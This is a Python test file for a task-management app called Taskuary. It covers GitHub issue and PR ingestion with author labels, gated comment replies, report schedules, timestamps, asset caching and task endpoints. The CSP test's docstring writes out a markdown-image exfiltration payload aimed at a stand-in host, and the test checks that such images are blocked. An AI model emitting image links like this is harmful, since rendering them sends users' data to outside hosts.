"""HTTP API tests over the real FastAPI app (TestClient; store lives in the temp
TASKUARY_HOME from conftest). Covers the all-UI settings surface: agents, report
connections, previews, mssql helpers, app settings.
"""
import json, unittest
from unittest import mock
from fastapi.testclient import TestClient
from taskuary import config, server
from taskuary.reports import REGISTRY
from taskuary.testing import Factory
from tests.memlines import teaching

c = TestClient(server.app)


class GithubIngestTests(unittest.TestCase):
    ITEMS = [
        {'number': 1, 'title': 'Bug: importer crashes', 'body': 'stack trace here', 'html_url': 'https://x/1',
         'updated_at': '2026-08-20T10:00:00Z', 'user': {'login': 'teammate'}, 'author_association': 'MEMBER'},
        {'number': 2, 'title': 'Add my feature', 'body': 'please merge', 'html_url': 'https://x/2',
         'updated_at': '2026-08-20T11:00:00Z', 'user': {'login': 'drive-by'},
         'author_association': 'FIRST_TIME_CONTRIBUTOR', 'pull_request': {'url': 'https://x/pr/2'}},
    ]

    def test_per_repo_modes_and_the_contributor_line(self):
        """Issues and PRs are the source's own call per repo - and every item leads with WHO
        wrote it, so triage judges a stranger's PR on a public repo for what it is."""
        from datetime import datetime
        from taskuary.store import MemoryStore
        from taskuary.channels import ingest_github_issues
        s = MemoryStore()
        seen = {}
        fake = lambda sys_, usr, **kw: seen.update(usr=usr) or '{"intent": "task", "why": "bug"}'
        src = {'Address': 'org/app', 'ConfigJson': '{"issues": "tasks", "prs": "feed"}'}
        with mock.patch('taskuary.github.list_items', return_value=self.ITEMS):
            n = ingest_github_issues(s, src, 'tok', datetime.now(), llm=fake)
        self.assertEqual(n, 2)
        msgs = s.scan_messages()
        pr = next(m for m in msgs if '#2' in m['Subject'])
        self.assertEqual((pr['Status'], pr['TaskId']), ('feed', None))   # PRs: shown, never triaged
        self.assertIn('FIRST_TIME_CONTRIBUTOR', pr['BodyText'])          # who is asking rides along
        issue = next(m for m in msgs if '#1' in m['Subject'])
        self.assertIsNotNone(issue['TaskId'])                            # issues: through triage
        self.assertIn('association: MEMBER', seen['usr'])                # ...and triage READ the author line
        s2 = MemoryStore()
        with mock.patch('taskuary.github.list_items', return_value=self.ITEMS):
            n2 = ingest_github_issues(s2, {'Address': 'org/app', 'ConfigJson': '{"issues": "off", "prs": "off"}'},
                                      'tok', __import__('datetime').datetime.now())
        self.assertEqual((n2, len(s2.scan_messages())), (0, 0))          # off = ignored entirely

    def test_a_repo_picker_alone_makes_github_poll(self):
        """The two-switch trap: 'PRs: tasks' on a repo did nothing while the connector card kept
        its default tool-only role - a Sync that pulled nothing and no error anywhere. An
        explicit picker IS the trigger intent now, and it beats a feed-only role too."""
        from taskuary.store import MemoryStore
        from taskuary import channels
        s = MemoryStore()
        gh = next(x for x in s.list_connectors() if x['Type'] == 'github')
        s.save_connector({'ConnectorId': gh['ConnectorId'], 'Active': 1, 'Secret': 'ghp_x'}, 'o')   # role: tool only
        s.save_source({'Channel': 'github', 'Address': 'org/app', 'ConnectorId': gh['ConnectorId'],
                       'Active': 1, 'ConfigJson': '{"prs": "tasks"}'}, 'o')
        items = [{'number': 5, 'title': 'Fix the export', 'body': 'diff attached', 'html_url': 'https://x/5',
                  'updated_at': '2026-08-20T10:00:00Z', 'user': {'login': 'kai'},
                  'author_association': 'CONTRIBUTOR', 'pull_request': {'url': 'https://x/pr/5'}}]
        with mock.patch('taskuary.github.list_items', return_value=items):
            self.assertEqual(channels.poll_channels(s), 1)                   # the picker alone polls it
        self.assertIn('org/app#5', s.feed()[0]['Subject'])
        # ...and an explicit 'tasks' wins over a feed-only role (feed would have filed it silently)
        s2 = MemoryStore()
        gh2 = next(x for x in s2.list_connectors() if x['Type'] == 'github')
        s2.save_connector({'ConnectorId': gh2['ConnectorId'], 'Active': 1, 'Secret': 'ghp_x', 'Roles': 'feed,tool'}, 'o')
        s2.save_source({'Channel': 'github', 'Address': 'org/app', 'ConnectorId': gh2['ConnectorId'],
                        'Active': 1, 'ConfigJson': '{"issues": "tasks"}'}, 'o')
        issue = [{'number': 6, 'title': 'Importer dies', 'body': 'trace', 'html_url': 'https://x/6',
                  'updated_at': '2026-08-20T10:00:00Z', 'user': {'login': 'kai'}, 'author_association': 'MEMBER'}]
        with mock.patch('taskuary.github.list_items', return_value=issue):
            channels.poll_channels(s2)
        self.assertNotEqual(s2.feed()[0]['MsgStatus'], 'feed')               # triaged, not just shown

    def _store(self, replies_on=False):
        from taskuary.store import MemoryStore
        s = MemoryStore()
        if replies_on:
            gh = next(x for x in s.list_connectors() if x['Type'] == 'github')
            s.save_connector({'ConnectorId': gh['ConnectorId'], 'ConfigJson': '{"reply_comments": true}'}, 'o')
        return s

    def test_finished_github_work_drafts_its_reply_whether_or_not_replies_are_on(self):
        """Answering a GitHub author means posting a PUBLIC comment - the owner's call (the card's
        'Reply to issue/PR authors'). The always-draft rule (PW-237): the draft is raised either way;
        with the switch off it cannot be SENT from here - Send is hidden, the reason said, and the
        owner's exit is Close without sending - but the answer itself is never suppressed."""
        from taskuary import wrapup
        for on, status, reviews in ((False, 'waiting', 0), (True, 'waiting', 0)):      # ...the card is the agent's to raise (2026-11-27)
            s = self._store(on)
            tid = s.create_task({'Title': 'pr work', 'Kind': 'coding'}, 'o')
            s.add_message({'TaskId': tid, 'ExternalId': 'gh:o/app#5', 'Channel': 'github',
                           'FromEmail': 'x@users.noreply.github.com', 'Status': 'routed'})
            with mock.patch('taskuary.llm.build_llm', return_value=None):
                wrapup.finish(s, tid)
            self.assertEqual(s.get_task(tid)['Status'], status)
            self.assertEqual(len([r for r in s.list_reviews('pending') if r['TaskId'] == tid]), reviews)

    def test_github_questions_are_drafted_even_with_replies_off_and_the_verdict_is_on_the_route(self):
        # PW-042/PW-044: a question is reply-needed whatever the channel can carry; with GitHub
        # replies off the task and draft still open, and the route says why it cannot be sent
        from taskuary.ingest import ingest_message
        ask = {'external_id': 'q1', 'channel': 'github', 'subject': 'o/app#7 question',
               'body': '[issue by kai - association: NONE]\nhow do I configure the importer here?',
               'from_email': 'kai@users.noreply.github.com', 'no_auto': True}
        reply_llm = lambda *a, **k: '{"intent": "reply_only", "why": "asks a question"}'
        s = self._store(False)
        with mock.patch('taskuary.ingest._spawn'):
            out = ingest_message(s, dict(ask), llm=reply_llm)
        self.assertEqual(out['status'], 'created')
        self.assertEqual(s.get_task(out['task_id'])['Kind'], 'reply'); self.assertTrue(s.task_has_tag(out['task_id'], 'reply-owed'))
        self.assertNotIn('GitHub replies are off', s.feed()[0]['RouteReason'])      # ...and nothing stands between it and his Send
        s2 = self._store(True)
        self.assertEqual(ingest_message(s2, dict(ask), llm=reply_llm)['status'], 'created')
        # the route row carries the classifier's verdict verbatim - the panel's why-it's-here line
        self.assertIn('triage: needs a reply - asks a question', s2.feed()[0]['RouteReason'])

    def test_approving_a_github_reply_posts_a_comment_only_when_allowed(self):
        from taskuary import outbound
        msg = {'Channel': 'github', 'ExternalId': 'gh:o/app#7', 'FromEmail': 'x@users.noreply.github.com'}
        s = self._store(False)                                              # ...his Send is the say-so, whatever a card switch said
        gh = next(x for x in s.list_connectors() if x['Type'] == 'github')
        s.save_connector({'ConnectorId': gh['ConnectorId'], 'Secret': 'ghp_x'}, 'o')
        seen = {}
        class R:
            def raise_for_status(self): pass
            def json(self): return {'html_url': 'https://gh/c/1'}
        with mock.patch('taskuary.github.requests.post',
                        side_effect=lambda url, **k: seen.update(url=url, body=k.get('json')) or R()):
            out = outbound.reply_to_message(s, msg, 'answer text')
        self.assertEqual((out['channel'], out['to']), ('github', ['o/app#7']))
        self.assertIn('/repos/o/app/issues/7/comments', seen['url'])
        self.assertEqual(seen['body']['body'], 'answer text')

    def test_a_github_reply_finds_its_item_from_the_ids_rows_really_carry(self):
        # a stored item is a revision ('#7@<hash>') and a comment '#7:c<id>' - the bare '#7' above never happens (#205)
        from taskuary import outbound
        s = self._store(True)
        gh = next(x for x in s.list_connectors() if x['Type'] == 'github')
        s.save_connector({'ConnectorId': gh['ConnectorId'], 'Secret': 'ghp_x'}, 'o')
        class R:
            def raise_for_status(self): pass
            def json(self): return {'html_url': 'https://gh/c/1'}
        for ext, conv in (('gh:o/app#7@1d75c0ffee12', 'gh:o/app#7'), ('gh:o/app#7:c123', 'gh:o/app#7'),
                          ('gh:o/app#7@1d75c0ffee12', None), ('gh:o/app#7:c123', None)):
            seen = {}
            msg = {'Channel': 'github', 'ExternalId': ext, 'ConversationId': conv, 'FromEmail': 'x@users.noreply.github.com'}
            with mock.patch('taskuary.github.requests.post', side_effect=lambda url, **k: seen.update(url=url) or R()):
                out = outbound.reply_to_message(s, msg, 'answer')
            self.assertEqual(out['to'], ['o/app#7'], ext)
            self.assertIn('/repos/o/app/issues/7/comments', seen['url'])

    def test_github_items_never_auto_dispatch(self):
        """An open repo must not start a coding agent per drive-by item: github messages carry
        no_auto, so they queue as needs-you while ordinary mail still self-dispatches."""
        from taskuary.store import MemoryStore
        from taskuary.ingest import ingest_message
        s = MemoryStore()
        s.set_setting('coding_auto_enabled', '1', 't')
        s.set_setting('owner_email', 'me@work.example', 't')      # the mail below is from a colleague: a KNOWN sender (senders.py gates strangers)
        spawned = []
        task_llm = lambda *a, **k: '{"intent": "task", "kind": "coding", "why": "work"}'   # explicit: an unnamed kind is general (PW-067)
        with mock.patch('taskuary.ingest._spawn', side_effect=lambda fn, *a: spawned.append(fn.__name__)):
            ingest_message(s, {'external_id': 'gh1', 'channel': 'github', 'subject': 'org/app#9 docs 404',
                               'body': '[issue by x - association: NONE]\nthe docs page 404s for new users',
                               'from_email': 'x@users.noreply.github.com', 'no_auto': True}, llm=task_llm)
            # a CODING task, so this one is eligible to dispatch at all - the point being
            # tested is no_auto, not the kind gate (see test_not_coding.py for that)
            ingest_message(s, {'external_id': 'm1', 'channel': 'email', 'subject': 'payroll import',
                               'body': 'the payroll import throws an exception - see jobs/payroll.py',
                               'from_email': 'boss@work.example'}, llm=task_llm)
        self.assertEqual(spawned, ['_auto_code'])                        # the mail dispatched; github queued


class ReportScheduleAndBrainTests(unittest.TestCase):
    def test_on_startup_reports_run_once_per_launch(self):
        """Local-first scheduling: the app is a window you open, so 'when I open it' is a real
        schedule - due exactly at launch, never on the 10-minute auto-sync."""
        from taskuary.store import MemoryStore
        from taskuary.reports import is_due, run_due_reports
        self.assertFalse(is_due({'on_startup': True}, None))
        self.assertTrue(is_due({'on_startup': True}, None, startup=True))
        self.assertTrue(is_due({'on_startup': True}, '2026-08-21 09:00:00', startup=True))
        s = MemoryStore()
        s.save_source({'Channel': 'report', 'Address': 'Boot check', 'Active': 1,
                       'ConfigJson': '{"type": "digest", "title": "Boot check", "on_startup": true}'}, 'o')
        run_due_reports(s)                                    # a plain sync leaves it alone
        self.assertFalse(any('Boot check' in (m['Subject'] or '') for m in s.scan_messages()))
        run_due_reports(s, startup=True)
        self.assertTrue(any('Boot check' in (m['Subject'] or '') for m in s.scan_messages()))

    def test_a_reports_schedule_words_carry_both_halves_and_the_guard(self):
        """TQ-0010: the seeded digest and Automation ideas both filed at 19:59 - one evening launch,
        exactly as designed. It read as an unexplained restart because every surface printed HALF the
        clock: "on startup" hid the Monday cron, and "on every app start" hid once_per_day's guard."""
        from taskuary.reports import schedule_words
        self.assertEqual(schedule_words({'daily_at': '08:00', 'on_startup': True, 'once_per_day': True}),
                         'daily at 08:00 + on app start (at most once a day)')
        self.assertEqual(schedule_words({'cron': '0 8 * * 1', 'on_startup': True, 'once_per_week': True}),
                         'Mondays at 08:00 + on app start (at most once a week)')
        self.assertEqual(schedule_words({'on_startup': True}), 'on app start')
        self.assertEqual(schedule_words({}), 'no schedule - run it by hand')

    def test_two_startup_reports_at_one_timestamp_are_one_launch(self):
        """The co-firing itself. A launch runs every STALE on_startup report in the same pass, so the
        seeded digest (once a day) and Automation ideas (once a week) share a minute on the first
        evening open - and the next open that day runs neither. One launch, not a restart to explain."""
        from taskuary.store import MemoryStore
        from taskuary.reports import is_due
        s = MemoryStore()
        from tests.digest_fixture import add_digest
        add_digest(s)                              # an older install, which still has both
        from tests.automate_fixture import add_automate
        add_automate(s)
        cfgs = {c['title']: c for c in (json.loads(x.get('ConfigJson') or '{}')
                                        for x in s.list_sources(active_only=False) if x.get('Channel') == 'report')
                if c.get('title') in ('Morning digest', 'Automation ideas')}
        self.assertEqual(len(cfgs), 2)
        for c in cfgs.values():
            self.assertTrue(is_due(c, None, startup=True))              # nothing filed yet: both greet the launch
            self.assertFalse(is_due(c, __import__('datetime').datetime.now().isoformat(sep=' '), startup=True))   # reopened after: neither repeats

    def test_cron_schedules_fire_once_per_slot_and_survive_a_closed_app(self):
        """Real 5-field cron: due when a scheduled minute passed since the last run - and a
        slot missed while the app was closed fires ONCE on reopen, not N times."""
        from datetime import datetime
        from taskuary.reports import cron_prev, is_due
        now = datetime(2026, 8, 21, 9, 0)                                     # a Friday
        self.assertEqual(cron_prev('0 8 * * *', now), datetime(2026, 8, 21, 8, 0))
        self.assertEqual(cron_prev('0 8 * * 1', now), datetime(2026, 8, 17, 8, 0))   # last Monday
        self.assertEqual(cron_prev('*/15 9-17 * * 1-5', now), datetime(2026, 8, 21, 9, 0))
        self.assertEqual(cron_prev('30 6 1 * *', now), datetime(2026, 8, 1, 6, 30))  # monthly
        self.assertEqual(cron_prev('0 8 * * 7', now), cron_prev('0 8 * * 0', now))   # 7 = Sunday too
        self.assertIsNone(cron_prev('not a cron', now))
        self.assertIsNone(cron_prev('99 8 * * *', now))                       # out of range = malformed
        today = datetime.now().strftime('%Y-%m-%d')
        self.assertTrue(is_due({'cron': '0 0 * * *'}, f'{(datetime.now().date().__str__())} 00:00:00'
                               .replace(today, '2020-01-01')))                # slot passed since last run
        self.assertFalse(is_due({'cron': '0 0 * * *'}, f'{today} 00:30:00'))  # already ran after the slot
        is_due({'cron': 'garbage here'}, f'{today} 00:30:00')                 # malformed: never raises

    def test_sloppy_schedules_never_kill_the_poll_thread(self):
        """daily_at typed as '8' (no colon) raised an unpack error that took the WHOLE startup
        poll thread down - every report and every channel with it. Tolerance, then defaults."""
        from taskuary.reports import is_due
        self.assertTrue(is_due({'daily_at': '0'}, '2020-01-01 00:00:00'))    # colon-less parses (0 = 00:00)
        self.assertFalse(is_due({'daily_at': '23:59'}, __import__('datetime').datetime.now()
                                .strftime('%Y-%m-%d %H:%M:%S')))
        for junk in ('eightish', '25:99:00', ''):
            is_due({'daily_at': junk}, '2026-08-20 07:00:00')                # must not raise
        is_due({'every_minutes': 'thirty'}, '2026-08-20 07:00:00')           # ditto

    def test_a_report_names_its_own_brain_and_model(self):
        """cfg['ai_brain'] + cfg['ai_model']: the weekly review gets the heavy model while the
        pings stay on the cheap tier - unset falls back to the triage brain."""
        from taskuary.store import MemoryStore
        from taskuary.reports import report_llm
        s = MemoryStore()
        ol = next(x for x in s.list_connectors() if x['Type'] == 'ollama')
        s.save_connector({'ConnectorId': ol['ConnectorId'], 'Active': 1, 'ConfigJson': '{"model": "small"}'}, 'o')
        seen = {}
        class R:
            status_code, text = 200, ''
            def raise_for_status(self): pass
            def json(self): return {'choices': [{'message': {'content': 'ok'}}]}
        with mock.patch('taskuary.llm.requests.post', side_effect=lambda url, **k: seen.update(body=k.get('json')) or R()):
            report_llm(s, {'ai_brain': 'connector:ollama', 'ai_model': 'qwen2.5:14b'}, None)('sys', 'user')
        self.assertEqual(seen['body']['model'], 'qwen2.5:14b')   # the report's model, not the connector's
        self.assertIs(report_llm(s, {}, 'DEFAULT'), 'DEFAULT')   # unset: whatever the caller uses


class TimelineClockTests(unittest.TestCase):
    def test_timestamps_land_on_one_clock(self):
        """A single path storing raw UTC ISO ('...T18:44:00Z') string-sorted above LATER local
        rows ('T' > ' ' at position 10) while displaying as the local afternoon - a timeline
        visibly out of order. Every channel funnels through one normalizing gate now, and a
        heal rewrites rows written before the gate existed."""
        from datetime import datetime
        from taskuary.store import MemoryStore, norm_stamp
        utc = '2026-08-21T18:44:00Z'
        want = (datetime.fromisoformat('2026-08-21T18:44:00+00:00').astimezone()
                .replace(tzinfo=None).isoformat(sep=' ', timespec='seconds'))
        self.assertEqual(norm_stamp(utc), want)
        self.assertNotIn('T', norm_stamp(utc))
        self.assertEqual(norm_stamp('2026-08-21 14:44:00'), '2026-08-21 14:44:00')  # local: untouched
        self.assertEqual(norm_stamp('yesterday-ish'), 'yesterday-ish')              # unparseable passes
        from taskuary.ingest import ingest_message
        s = MemoryStore()
        ingest_message(s, {'external_id': 'tz1', 'channel': 'api', 'subject': 'notice',
                           'body': 'this is an automated notice, no action needed', 'sent_at': utc})
        self.assertEqual(s.feed()[0]['SentAt'], want)
        import os, tempfile
        from taskuary.store import SQLiteStore
        p = os.path.join(tempfile.mkdtemp(), 't.db')
        s2 = SQLiteStore(p)
        s2.add_message({'ExternalId': 'old', 'Channel': 'email', 'Subject': 'old', 'Status': 'filed'})
        s2._exec('UPDATE message SET SentAt=? WHERE ExternalId=?', (utc, 'old'))
        s2.close()
        s3 = SQLiteStore(p)                                                          # reopen = heal
        self.assertEqual(s3._one("SELECT SentAt FROM message WHERE ExternalId='old'")['SentAt'], want)
        s3.close()


class ApiTests(unittest.TestCase):
    def test_index_serves_ui(self):
        r = c.get('/')
        self.assertEqual(r.status_code, 200); self.assertIn('Taskuary', r.text); self.assertIn('assets/index-', r.text)
        js = r.text.split('assets/')[1].split('"')[0]
        self.assertEqual(c.get(f'/assets/{js}').status_code, 200)

    def test_hashed_assets_go_compressed_and_cached_for_good(self):
        """The entry chunk is ~1.8 MB: raw and uncached it was most of a cold load. Gzip for a browser that asks, the same
        bytes once decoded, and `immutable` because a new build renames every file."""
        import gzip
        js = c.get('/').text.split('assets/')[1].split('"')[0]
        raw = c.get(f'/assets/{js}', headers={'Accept-Encoding': 'identity'})
        self.assertNotIn('content-encoding', raw.headers)
        self.assertIn('immutable', raw.headers['cache-control'])
        gz = c.get(f'/assets/{js}', headers={'Accept-Encoding': 'gzip, deflate'})   # httpx decodes; the header says what came
        self.assertEqual(gz.headers.get('content-encoding'), 'gzip')
        self.assertEqual(gz.content, raw.content)
        self.assertIn('immutable', gz.headers['cache-control']); self.assertEqual(gz.headers.get('vary'), 'Accept-Encoding')
        self.assertLess(int(gz.headers['content-length']), len(raw.content) // 2)
        self.assertEqual(c.get('/assets/no-such-file.js').status_code, 404)
        self.assertIn('no-store', c.get('/').headers['cache-control'])                   # the page that names them never caches

    def test_hashed_assets_retired_during_gzip_read(self):
        from pathlib import Path
        from tempfile import TemporaryDirectory
        with TemporaryDirectory() as root:
            current, previous = Path(root, 'current'), Path(root, 'previous')
            current.mkdir()
            previous.mkdir()
            chunk = current / 'Bolt-12345678.js'
            chunk.write_bytes(b'export default 1')
            read = Path.read_bytes

            def retire(path):
                if path == chunk:
                    chunk.rename(previous / chunk.name)
                return read(path)

            with mock.patch.object(server._static_assets, 'all_directories', [str(current), str(previous)]), \
                    mock.patch.object(Path, 'read_bytes', retire):
                response = c.get('/assets/' + chunk.name, headers={'Accept-Encoding': 'gzip'})
                self.assertFalse(chunk.exists())
                self.assertEqual(response.content, b'export default 1')
                self.assertEqual(c.get('/assets/' + chunk.name).content, response.content)

    def test_the_page_loads_no_picture_from_another_site(self):
        """Agent notes, reports and chat render as markdown, and `![](https://x.example/?d=<data>)` in
        any of them was a request carrying that data out the moment the owner opened the card. No
        default-src: scripts, styles and fonts keep loading as they did; only pictures are pinned."""
        csp = c.get('/').headers.get('content-security-policy', '')
        self.assertIn("img-src 'self' data: blob:", csp)
        self.assertNotIn('default-src', csp)

    def test_failed_triage_can_retry_once_without_duplicate_tasks(self):
        mid = server.store.add_message({'ExternalId': 'retry-triage-unique-93f2', 'Channel': 'email',
                                        'ConversationId': 'retry-triage-conversation-93f2',
                                        'Subject': 'zz-retriage-unique-93f2',
                                        'BodyText': 'Please perform zz-retriage-unique-93f2.',
                                        'FromEmail': 'retry@work.example', 'Status': 'filed'})
        server.store.add_route(mid, None, 'file', None,
                               'AI triage returned an answer it could not read as a verdict - filed rather than assumed to be work',
                               [], 'triage', raw_output='maybe a task', parse_error='JSONDecodeError')
        verdict = lambda *args, **kwargs: '{"intent":"task","kind":"task","why":"the owner must do it"}'
        with mock.patch.object(server, '_llm', return_value=verdict):
            first = c.post(f'/api/messages/{mid}/retriage')
            second = c.post(f'/api/messages/{mid}/retriage')
        self.assertEqual(first.status_code, 200)
        tid = first.json()['task_id']
        self.assertIsNotNone(tid)
        self.assertEqual((server.store.get_message(mid)['TaskId'], server.store.get_task(tid)['Kind']), (tid, 'general'))      # the one arrival rule: his own list's kind is the general agent's
        self.assertEqual(second.status_code, 409)

    def test_task_crud_and_board(self):
        tid = c.post('/api/tasks', json={'Title': 'do the thing'}).json()['taskId']
        self.assertTrue(any(t['TaskId'] == tid for t in c.get('/api/tasks').json()['data']))
        c.patch(f'/api/tasks/{tid}', json={'Status': 'done'})
        self.assertEqual(c.get(f'/api/tasks/{tid}').json()['task']['Status'], 'done')

    def test_a_typed_ask_is_not_its_own_title(self):
        """+ New filed the whole request as the title (TQ-1215): it is cut at a word to one line, the words kept as the Summary."""
        ask = 'Find every commercial building within three miles of 1 Example Way, then find the direct email of each owner ' * 3
        t = server.store.get_task(c.post('/api/tasks', json={'Title': ask}).json()['taskId'])
        self.assertLessEqual(len(t['Title']), 121)
        self.assertTrue(t['Title'].endswith('…') and ask.startswith(t['Title'][:-1]))
        self.assertEqual(t['Summary'], ask)
        typed = server.store.get_task(c.post('/api/tasks', json={'Title': ask, 'Summary': 'as typed'}).json()['taskId'])
        self.assertEqual(typed['Summary'], 'as typed')
        self.assertEqual(server.store.get_task(c.post('/api/tasks', json={'Title': 'do the thing'}).json()['taskId'])['Title'], 'Do the thing')

    def test_the_list_row_carries_its_checklist(self):
        """The sidebar draws each row's progress, and list_tasks' SELECT t.* already ships the
        column - so the bar costs no extra request and no wider payload. Pinned here because the
        rail would silently lose its progress line if the list ever narrowed its columns."""
        tid = c.post('/api/tasks', json={'Title': 'three steps'}).json()['taskId']
        items = c.put(f'/api/tasks/{tid}/checklist', json={'items': ['read the log', 'find the cause', 'say what to rerun']}).json()['checklist']
        self.assertEqual(len(items), 3)
        c.patch(f'/api/tasks/{tid}/checklist/{items[0]["id"]}', json={'done': True})
        row = next(t for t in c.get('/api/tasks').json()['data'] if t['TaskId'] == tid)
        drawn = json.loads(row['Checklist'])
        self.assertEqual((len(drawn), sum(1 for i in drawn if i.get('done'))), (3, 1))

    def test_ticking_the_last_item_leaves_the_close_to_mark_done(self):
        """Tick them all, then Mark done (T16, the owner, 2026-09-25: "they should click all the do's and then hit mark
        done"). The last tick used to close the task (TQ-0626, 2026-09-18) - a second close that behaved unlike the
        first: it followed the task into Done while Mark done moved on."""
        tid = c.post('/api/tasks', json={'Title': 'two steps'}).json()['taskId']
        a, b = c.put(f'/api/tasks/{tid}/checklist', json={'items': ['fix it', 'tell her']}).json()['checklist']
        c.patch(f'/api/tasks/{tid}/checklist/{a["id"]}', json={'done': True})
        self.assertFalse(c.patch(f'/api/tasks/{tid}/checklist/{b["id"]}', json={'done': True}).json()['closed'])
        self.assertEqual(c.get(f'/api/tasks/{tid}').json()['task']['Status'], 'open')

    def test_closing_or_dropping_leaves_individual_boxes_unchanged(self):
        boxes = lambda tid: [i['done'] for i in json.loads(c.get(f'/api/tasks/{tid}').json()['task']['Checklist'])]
        tid = c.post('/api/tasks', json={'Title': 'three steps'}).json()['taskId']
        items = c.put(f'/api/tasks/{tid}/checklist', json={'items': ['read the log', 'find the cause', 'say what to rerun']}).json()['checklist']
        c.patch(f'/api/tasks/{tid}/checklist/{items[0]["id"]}', json={'done': True})
        c.patch(f'/api/tasks/{tid}', json={'Status': 'done'})
        task = c.get(f'/api/tasks/{tid}').json()['task']
        self.assertEqual(task['Status'], 'done')
        self.assertTrue(task['ClosedAt'])
        self.assertEqual(boxes(tid), [True, False, False])
        c.patch(f'/api/tasks/{tid}', json={'Status': 'open'})
        self.assertEqual(boxes(tid), [True, False, False])
        other = c.post('/api/tasks', json={'Title': 'never mind'}).json()['taskId']
        c.put(f'/api/tasks/{other}/checklist', json={'items': ['one', 'two']})
        c.patch(f'/api/tasks/{other}', json={'Status': 'dropped'})
        self.assertEqual(boxes(other), [False, False])

    def test_active_tasks_omit_old_done(self):
        """Board/Studio ask ?active=1 so they do not ship every finished task ever."""
        fx = Factory(server.store)
        live = fx.open_task().tid
        old = fx.old_done().tid
        active = {t['TaskId'] for t in c.get('/api/tasks', params={'active': True}).json()['data']}
        all_ids = {t['TaskId'] for t in c.get('/api/tasks').json()['data']}
        self.assertIn(live, active)
        self.assertNotIn(old, active)
        self.assertIn(old, all_ids)

    def test_the_search_runs_here_and_ships_nothing_to_be_searched(self):
        """The Tasks tab used to open by asking for every task ever plus six GROUP_CONCAT columns
        aggregated over the WHOLE message table - 34ms of a 35ms query and 69KB of a 319KB payload
        on a real store, on every open, so that the browser could filter locally. ?q= answers the
        same questions from SQL; the report label's source is the one aggregate that stays.
        """
        fx = Factory(server.store)
        tid = fx.open_task().tid
        server.store.add_message({'TaskId': tid, 'Channel': 'email', 'SourceName': 'inbox',
                                  'Subject': 'the searchable subject', 'FromName': 'Rachel',
                                  'Status': 'routed'})
        row = next(t for t in c.get('/api/tasks', params={'active': True}).json()['data'] if t['TaskId'] == tid)
        self.assertIn('SearchSources', row)                   # "Report - <source>" still draws
        for gone in ('SearchSubjects', 'SearchPeople', 'SearchEmails', 'SearchChannels',
                     'SearchExternalIds', 'SearchLinks'):
            self.assertNotIn(gone, row, f'{gone} is shipped to nobody now')
        hits = c.get('/api/tasks', params={'q': 'searchable subject'}).json()['data']
        self.assertIn(tid, [t['TaskId'] for t in hits])
        self.assertIn(tid, [t['TaskId'] for t in c.get('/api/tasks', params={'q': 'Rachel'}).json()['data']])
        self.assertEqual(c.get('/api/tasks', params={'q': 'no such words here'}).json()['data'], [])

    def test_feed_304s_when_nothing_changed(self):
        from taskuary import chatlog
        chatlog.settled(10)         # ...an earlier test's card write still landing moves the feed's tag between the two reads
        r1 = c.get('/api/feed')
        self.assertEqual(r1.status_code, 200)
        tag = r1.headers.get('etag')
        self.assertTrue(tag)
        r2 = c.get('/api/feed', headers={'If-None-Match': tag})
        self.assertEqual(r2.status_code, 304)
        Factory(server.store).filed_fyi(subject='etag-new')
        r3 = c.get('/api/feed', headers={'If-None-Match': tag})
        self.assertEqual(r3.status_code, 200)
        self.assertTrue(any(m['Subject'] == 'etag-new' for m in r3.json()['data']))

    def test_decide_accepts_explicit_null_final_text(self):
        # the UI sends {"verb": "reject", "final_text": null} - pydantic v2 422'd on the
        # explicit null (str = None is not Optional), which blanked the Review screen
        p = Factory(server.store).pending_draft()
        r = c.post(f'/api/reviews/{p.rid}/decide', json={'verb': 'reject', 'final_text': None})
        self.assertEqual(r.status_code, 200)
        self.assertFalse(any(x['ReviewId'] == p.rid for x in c.get('/api/reviews', params={'status': 'pending'}).json()['data']))
        # explicit nulls must be accepted across the board (create-task dialog sends them)
        self.assertEqual(c.post('/api/tasks', json={'Title': 't2', 'Summary': None, 'Tags': None}).status_code, 200)

    def test_split_suggest_asks_the_brain_and_split_makes_the_second_task(self):
        tid = c.post('/api/tasks', json={'Title': 'PTO import failing',
                                         'Summary': 'Please fix the mapping. Also add the 112 active employees.'}).json()['taskId']
        with mock.patch.object(server, '_llm', lambda: (lambda sysmsg, user, mt=None:
                '{"two": true, "why": "two asks", "first": {"title": "Fix the mapping", "summary": "x"},'
                ' "second": {"title": "Add the 112 active employees", "summary": "y"}}')):
            sug = c.get(f'/api/tasks/{tid}/split/suggest').json()
        self.assertEqual((sug['ai'], sug['two'], sug['second']['title']), (True, True, 'Add the 112 active employees'))
        # with no AI connector it still answers - the owner types the second job themselves
        self.assertFalse(c.get(f'/api/tasks/{tid}/split/suggest').json()['ai'])
        r = c.post(f'/api/tasks/{tid}/split', json={'first': sug['first'], 'second': sug['second']})
        new = r.json()['taskId']
        self.assertEqual(c.get(f'/api/tasks/{new}').json()['task']['Title'], 'Add the 112 active employees')
        self.assertEqual(c.get(f'/api/tasks/{tid}').json()['task']['Title'], 'Fix the mapping')
        self.assertEqual(c.post(f'/api/tasks/{tid}/split', json={'second': {'title': ''}}).status_code, 422)
        self.assertEqual(c.get('/api/tasks/999999/split/suggest').status_code, 404)

    def test_merge_folds_one_task_into_the_other_and_refuses_nonsense(self):
        keep = c.post('/api/tasks', json={'Title': 'Roster work', 'Summary': 'add the employees'}).json()['taskId']
        dupe = c.post('/api/tasks', json={'Title': 'Add the employees to the roster'}).json()['taskId']
        cands = c.get(f'/api/tasks/{dupe}/merge-candidates').json()['data']
        self.assertIn(keep, [x['task_id'] for x in cands])
        self.assertTrue(all('why' in x and 'ref' in x for x in cands))
        out = c.post(f'/api/tasks/{dupe}/merge', json={'into': keep}).json()
        self.assertEqual(out['task_id'], keep)
        self.assertEqual(c.get(f'/api/tasks/{dupe}').json()['task']['Status'], 'dropped')
        self.assertEqual(c.post(f'/api/tasks/{keep}/merge', json={'into': keep}).status_code, 422)
        self.assertEqual(c.post(f'/api/tasks/{keep}/merge', json={'into': 999999}).status_code, 404)

    def test_merge_candidates_take_a_search_and_offer_closed_tasks_marked(self):
        shut = c.post('/api/tasks', json={'Title': 'Spendly card limits for Ray Colton'}).json()['taskId']
        server.store.update_task(shut, {'Status': 'done'}, 'owner')
        me = c.post('/api/tasks', json={'Title': 'Order a desk'}).json()['taskId']
        for q in (str(shut), f'TQ-{shut:04d}', 'spendly ray'):
            got = c.get(f'/api/tasks/{me}/merge-candidates', params={'q': q}).json()['data']
            self.assertEqual([(x['task_id'], x['closed']) for x in got], [(shut, True)], q)
        out = c.post(f'/api/tasks/{me}/merge', json={'into': shut}).json()
        self.assertTrue(out['reopened'])
